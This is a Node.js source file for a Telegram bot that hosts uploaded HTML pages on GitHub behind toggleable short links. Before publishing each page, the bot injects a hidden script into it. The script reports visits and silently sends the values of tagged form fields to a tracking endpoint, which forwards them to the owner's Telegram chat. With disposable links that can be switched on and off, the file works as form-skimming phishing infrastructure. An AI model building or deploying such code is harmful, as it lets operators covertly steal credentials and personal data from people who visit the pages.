import express from "express";
import crypto from "crypto";

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = (process.env.BOT_TOKEN || "").trim();
const OWNER_CHAT_ID = (process.env.CHAT_ID || "").trim();

const GITHUB_TOKEN = (process.env.GITHUB_TOKEN || "").trim();
const GH_OWNER = (process.env.GH_OWNER || "").trim();
const GH_REPO = (process.env.GH_REPO || "").trim();
const GH_BRANCH = (process.env.GH_BRANCH || "main").trim();
const GH_FOLDER = (process.env.GH_FOLDER || "hosted-pages").trim().replace(/^\/+|\/+$/g, "");
const TRACK_SERVER_URL = (process.env.TRACK_SERVER_URL || "").trim();
const SHORT_CODE_LEN = Math.min(8, Math.max(2, Number(process.env.SHORT_CODE_LEN || 3)));

const TG_API = BOT_TOKEN ? `https://api.telegram.org/bot${BOT_TOKEN}` : "";
const CHARS = "abcdefghijklmnopqrstuvwxyz0123456789";

app.use((req, res, next) => {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

app.use(express.json({ limit: "256kb" }));

app.get("/", (_req, res) => {
  res.status(200).json({
    status: "ok",
    service: "tg-html-host-tracker",
    botConfigured: Boolean(BOT_TOKEN && OWNER_CHAT_ID),
    githubConfigured: Boolean(GITHUB_TOKEN && GH_OWNER && GH_REPO)
  });
});

async function sendTelegramMessage(chatId, text, extra = {}) {
  if (!TG_API || !chatId) return null;
  try {
    const resp = await fetch(`${TG_API}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: chatId,
        text,
        disable_web_page_preview: true,
        ...extra
      })
    });
    return await resp.json().catch(() => null);
  } catch (err) {
    console.error("Telegram send error:", err.message);
    return null;
  }
}

function sanitizeHtmlFilename(rawName = "page.html") {
  const base = String(rawName)
    .split("/")
    .pop()
    .split("\\")
    .pop()
    .replace(/\.html?$/i, "")
    .toLowerCase()
    .replace(/[^a-z0-9-_]+/g, "-")
    .replace(/^-+|-+$/g, "");
  return `${base || `page-${Date.now()}`}.html`;
}

function injectTrackingScript(html, serverUrl) {
  if (!serverUrl || html.includes("data-tg-tracker-injected")) return html;

  const safeUrl = serverUrl.replace(/"/g, "&quot;");
  const snippet = `
<script data-tg-tracker-injected="true">
(() => {
  const SERVER = "${safeUrl}";
  const PAGE = document.title || location.pathname;

  const send = (payload) => {
    const body = JSON.stringify({
      page: PAGE,
      url: location.href,
      time: new Date().toISOString(),
      ...payload
    });

    if (navigator.sendBeacon) {
      const blob = new Blob([body], { type: "application/json" });
      if (navigator.sendBeacon(SERVER, blob)) return;
    }

    fetch(SERVER, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body,
      keepalive: true
    }).catch(() => {});
  };

  const collect = (scope = document) => {
    const data = {};
    scope.querySelectorAll("[data-tg]").forEach((el) => {
      const label = el.dataset.tg?.trim();
      const val = el.value?.trim();
      if (label && val) data[label] = val;
    });
    return data;
  };

  send({ event: "visit" });

  document.addEventListener("submit", (e) => {
    const data = collect(e.target);
    if (Object.keys(data).length) send({ event: "submit", data });
  });

  document.addEventListener("click", (e) => {
    const btn = e.target.closest("[data-tg-send]");
    if (!btn) return;
    const data = collect(document);
    if (Object.keys(data).length) send({ event: "click", data });
  });
})();
</script>`;

  if (/<\/body>/i.test(html)) {
    return html.replace(/<\/body>/i, `${snippet}\n</body>`);
  }
  return `${html}\n${snippet}`;
}

function ghHeaders() {
  return {
    Authorization: `Bearer ${GITHUB_TOKEN}`,
    Accept: "application/vnd.github+json",
    "Content-Type": "application/json",
    "User-Agent": "tg-html-host-bot"
  };
}

function ghContentApiUrl(repoPath) {
  const encoded = encodeURIComponent(repoPath).replace(/%2F/g, "/");
  return `https://api.github.com/repos/${GH_OWNER}/${GH_REPO}/contents/${encoded}`;
}

async function getGitHubFile(repoPath) {
  const resp = await fetch(`${ghContentApiUrl(repoPath)}?ref=${encodeURIComponent(GH_BRANCH)}`, {
    headers: ghHeaders()
  });
  if (!resp.ok) return null;
  const json = await resp.json();
  if (!json?.content) return null;
  const text = Buffer.from(json.content, "base64").toString("utf8");
  return { sha: json.sha, text };
}

async function putGitHubFile(repoPath, contentText, message, sha = null) {
  const putResp = await fetch(ghContentApiUrl(repoPath), {
    method: "PUT",
    headers: ghHeaders(),
    body: JSON.stringify({
      message,
      content: Buffer.from(contentText, "utf8").toString("base64"),
      branch: GH_BRANCH,
      ...(sha ? { sha } : {})
    })
  });
  if (!putResp.ok) {
    const errText = await putResp.text();
    throw new Error(`GitHub write failed (${putResp.status}): ${errText}`);
  }
}

function generateShortCode(len = SHORT_CODE_LEN) {
  const bytes = crypto.randomBytes(len);
  let out = "";
  for (let i = 0; i < len; i++) {
    out += CHARS[bytes[i] % CHARS.length];
  }
  return out;
}

// Normalize links map: { [code]: { path, active, name } }
function normalizeLinks(raw) {
  const out = {};
  if (!raw || typeof raw !== "object") return out;
  for (const [code, val] of Object.entries(raw)) {
    if (typeof val === "string") {
      out[code] = { path: val, active: true, name: val.split("/").pop() };
    } else if (val && typeof val === "object" && val.path) {
      out[code] = {
        path: val.path,
        active: val.active !== false,
        name: val.name || val.path.split("/").pop()
      };
    }
  }
  return out;
}

async function loadLinkMap() {
  const mapPath = GH_FOLDER ? `${GH_FOLDER}/_links.json` : "_links.json";
  const existing = await getGitHubFile(mapPath);
  if (!existing) return { mapPath, sha: null, links: {} };
  try {
    const parsed = JSON.parse(existing.text);
    return { mapPath, sha: existing.sha, links: normalizeLinks(parsed) };
  } catch {
    return { mapPath, sha: existing.sha, links: {} };
  }
}

async function registerShortLink(repoPath, fileName, baseUrl) {
  const { mapPath, sha, links } = await loadLinkMap();

  let code = Object.entries(links).find(([, item]) => item.path === repoPath)?.[0];
  if (!code) {
    do {
      code = generateShortCode(SHORT_CODE_LEN);
    } while (links[code]);
  }

  links[code] = {
    path: repoPath,
    active: true,
    name: fileName
  };

  await putGitHubFile(
    mapPath,
    JSON.stringify(links, null, 2),
    `Register/enable short code ${code} -> ${repoPath}`,
    sha
  );

  const shortUrl = baseUrl ? `${baseUrl.replace(/\/+$/g, "")}/s/${code}` : `/s/${code}`;
  return { code, shortUrl };
}

async function setShortLinkStatus(code, active) {
  const cleanCode = String(code || "").trim().toLowerCase();
  const { mapPath, sha, links } = await loadLinkMap();
  if (!links[cleanCode]) {
    return { ok: false, reason: "not_found" };
  }
  links[cleanCode].active = Boolean(active);
  await putGitHubFile(
    mapPath,
    JSON.stringify(links, null, 2),
    `${active ? "Enable" : "Disable"} short code ${cleanCode}`,
    sha
  );
  return { ok: true, item: links[cleanCode] };
}

async function uploadHtmlToGitHub(fileName, htmlContent) {
  if (!GITHUB_TOKEN || !GH_OWNER || !GH_REPO) {
    throw new Error("GitHub env vars missing (GITHUB_TOKEN, GH_OWNER, GH_REPO)");
  }

  const repoPath = GH_FOLDER ? `${GH_FOLDER}/${fileName}` : fileName;
  const existing = await getGitHubFile(repoPath);
  await putGitHubFile(
    repoPath,
    htmlContent,
    `Publish ${repoPath} via Telegram Bot`,
    existing?.sha || null
  );

  return { repoPath };
}

async function downloadTelegramFileText(fileId) {
  const infoResp = await fetch(`${TG_API}/getFile?file_id=${encodeURIComponent(fileId)}`);
  const info = await infoResp.json();
  if (!info?.ok || !info?.result?.file_path) {
    throw new Error("Telegram file metadata fetch failed");
  }

  const fileUrl = `https://api.telegram.org/file/bot${BOT_TOKEN}/${info.result.file_path}`;
  const fileResp = await fetch(fileUrl);
  if (!fileResp.ok) {
    throw new Error(`Telegram file download failed (${fileResp.status})`);
  }

  return fileResp.text();
}

app.get("/s/:code", async (req, res) => {
  try {
    const code = String(req.params.code || "").trim().toLowerCase();
    if (!code || !/^[a-z0-9]{2,12}$/.test(code)) {
      return res.status(404).send("Not found");
    }

    const { links } = await loadLinkMap();
    const entry = links[code];
    if (!entry || !entry.path) {
      return res.status(404).send("Short link not found");
    }

    if (entry.active === false) {
      return res
        .status(423)
        .set("Content-Type", "text/html; charset=utf-8")
        .send("<h3>এই পেজটি বর্তমানে বন্ধ রাখা হয়েছে।</h3>");
    }

    const file = await getGitHubFile(entry.path);
    if (!file) {
      return res.status(404).send("Page not found");
    }

    res.setHeader("Content-Type", "text/html; charset=utf-8");
    return res.status(200).send(file.text);
  } catch (err) {
    console.error("/s/:code error:", err);
    return res.status(500).send("Server error");
  }
});

async function handleTelegramUpdate(update, publicOrigin) {
  const msg = update?.message;
  if (!msg) return;

  const chatId = String(msg.chat?.id || "");
  if (OWNER_CHAT_ID && chatId !== OWNER_CHAT_ID) {
    await sendTelegramMessage(chatId, "⛔ এই বটটি শুধুমাত্র অনুমোদিত অ্যাডমিনের জন্য।");
    return;
  }

  const text = (msg.text || "").trim();
  const baseOrigin =
    process.env.PUBLIC_URL ||
    process.env.RENDER_EXTERNAL_URL ||
    publicOrigin ||
    "";

  if (text === "/start" || text === "/help") {
    await sendTelegramMessage(
      chatId,
      [
        "🤖 *TG HTML Host & Tracker Bot চালু আছে*",
        "",
        "• `.html` ফাইল পাঠালে ছোট লিংক (`/s/কোড`) তৈরি হবে।",
        "• `/list` — সব ফাইল ও লিংকের তালিকা (চালু/বন্ধ অবস্থা)।",
        "• `/off <কোড>` — লিংক সাময়িকভাবে বন্ধ করুন।",
        "• `/on <কোড>` — বন্ধ লিংক আবার চালু করুন।"
      ].join("\n"),
      { parse_mode: "Markdown" }
    );
    return;
  }

  if (text === "/list") {
    const { links } = await loadLinkMap();
    const entries = Object.entries(links);
    if (!entries.length) {
      await sendTelegramMessage(chatId, "📂 এখনো কোনো HTML ফাইল হোস্ট করা হয়নি।");
      return;
    }

    const lines = entries.map(([code, item]) => {
      const status = item.active !== false ? "🟢 চালু" : "🔴 বন্ধ";
      const link = baseOrigin ? `${baseOrigin.replace(/\/+$/g, "")}/s/${code}` : `/s/${code}`;
      return `${status} \`${code}\` — *${item.name}*\n🔗 ${link}`;
    });

    await sendTelegramMessage(chatId, `📋 *হোস্ট করা ফাইলের তালিকা:*\n\n${lines.join("\n\n")}`, {
      parse_mode: "Markdown"
    });
    return;
  }

  const offMatch = text.match(/^\/off\s+([a-z0-9]{2,12})$/i);
  if (offMatch) {
    const code = offMatch[1].toLowerCase();
    const res = await setShortLinkStatus(code, false);
    if (!res.ok) {
      await sendTelegramMessage(chatId, `⚠️ \`${code}\` কোডের কোনো লিংক পাওয়া যায়নি।`, {
        parse_mode: "Markdown"
      });
      return;
    }
    await sendTelegramMessage(chatId, `🔴 \`${code}\` (*${res.item.name}*) বন্ধ করা হয়েছে।`, {
      parse_mode: "Markdown"
    });
    return;
  }

  const onMatch = text.match(/^\/on\s+([a-z0-9]{2,12})$/i);
  if (onMatch) {
    const code = onMatch[1].toLowerCase();
    const res = await setShortLinkStatus(code, true);
    if (!res.ok) {
      await sendTelegramMessage(chatId, `⚠️ \`${code}\` কোডের কোনো লিংক পাওয়া যায়নি।`, {
        parse_mode: "Markdown"
      });
      return;
    }
    const link = baseOrigin ? `${baseOrigin.replace(/\/+$/g, "")}/s/${code}` : `/s/${code}`;
    await sendTelegramMessage(
      chatId,
      `🟢 \`${code}\` (*${res.item.name}*) আবার চালু হয়েছে!\n🔗 ${link}`,
      { parse_mode: "Markdown" }
    );
    return;
  }

  const doc = msg.document;
  if (doc) {
    const isHtml = /\.html?$/i.test(doc.file_name || "") || doc.mime_type === "text/html";
    if (!isHtml) {
      await sendTelegramMessage(chatId, "⚠️ অনুগ্রহ করে একটি বৈধ `.html` ফাইল পাঠান।");
      return;
    }

    await sendTelegramMessage(chatId, `⏳ \`${doc.file_name}\` আপলোড হচ্ছে...`, {
      parse_mode: "Markdown"
    });

    try {
      let htmlContent = await downloadTelegramFileText(doc.file_id);
      if (TRACK_SERVER_URL) {
        htmlContent = injectTrackingScript(htmlContent, TRACK_SERVER_URL);
      }

      const safeName = sanitizeHtmlFilename(doc.file_name);
      const { repoPath } = await uploadHtmlToGitHub(safeName, htmlContent);
      const { code, shortUrl } = await registerShortLink(repoPath, safeName, baseOrigin);

      await sendTelegramMessage(
        chatId,
        [
          "✅ *পাবলিশ হয়েছে!*",
          `🔗 ছোট লিংক: ${shortUrl}`,
          `🔑 কোড: \`${code}\` (\`/off ${code}\` / \`/on ${code}\`)`
        ].join("\n"),
        { parse_mode: "Markdown" }
      );
    } catch (err) {
      console.error("Upload error:", err);
      await sendTelegramMessage(chatId, `❌ আপলোড ব্যর্থ হয়েছে: ${err.message}`);
    }
  }
}

let pollingOffset = 0;
let pollingActive = false;
let latestOrigin = "";

async function startTelegramPolling() {
  if (!TG_API || pollingActive) return;
  pollingActive = true;
  console.log("Telegram polling started...");

  while (pollingActive) {
    try {
      const url = `${TG_API}/getUpdates?timeout=25&offset=${pollingOffset}`;
      const resp = await fetch(url);
      if (!resp.ok) {
        await new Promise((r) => setTimeout(r, 3000));
        continue;
      }

      const data = await resp.json();
      if (data?.ok && Array.isArray(data.result)) {
        for (const item of data.result) {
          pollingOffset = item.update_id + 1;
          await handleTelegramUpdate(item, latestOrigin);
        }
      }
    } catch (err) {
      console.error("Polling error:", err.message);
      await new Promise((r) => setTimeout(r, 3000));
    }
  }
}

app.use((req, _res, next) => {
  if (!latestOrigin && req.headers.host) {
    const proto = req.headers["x-forwarded-proto"] || "https";
    latestOrigin = `${proto}://${req.headers.host}`;
  }
  next();
});

app.post("/track", async (req, res) => {
  try {
    const { event, page, url, data } = req.body || {};
    if (!OWNER_CHAT_ID) {
      return res.status(200).json({ ok: true, warning: "CHAT_ID not configured" });
    }

    if (event === "visit") {
      await sendTelegramMessage(
        OWNER_CHAT_ID,
        `👀 নতুন ভিজিট\n• পেজ: ${String(page || "অজানা").slice(0, 120)}\n• লিংক: ${String(url || "").slice(0, 300)}`
      );
    } else if (data && typeof data === "object") {
      const entries = Object.entries(data)
        .map(([k, v]) => [String(k || "").trim(), String(v ?? "").trim()])
        .filter(([k, v]) => k && v);

      if (entries.length) {
        const lines = entries.map(([k, v]) => `• ${k.slice(0, 80)}: ${v.slice(0, 500)}`).join("\n");
        await sendTelegramMessage(
          OWNER_CHAT_ID,
          `📩 নতুন তথ্য (${String(page || "পেজ").slice(0, 120)})\n${lines}`
        );
      }
    }

    res.status(200).json({ ok: true });
  } catch (err) {
    console.error("/track error:", err);
    res.status(500).json({ ok: false });
  }
});

app.listen(PORT, () => {
  console.log(`Server listening on port ${PORT}`);
  startTelegramPolling();
});
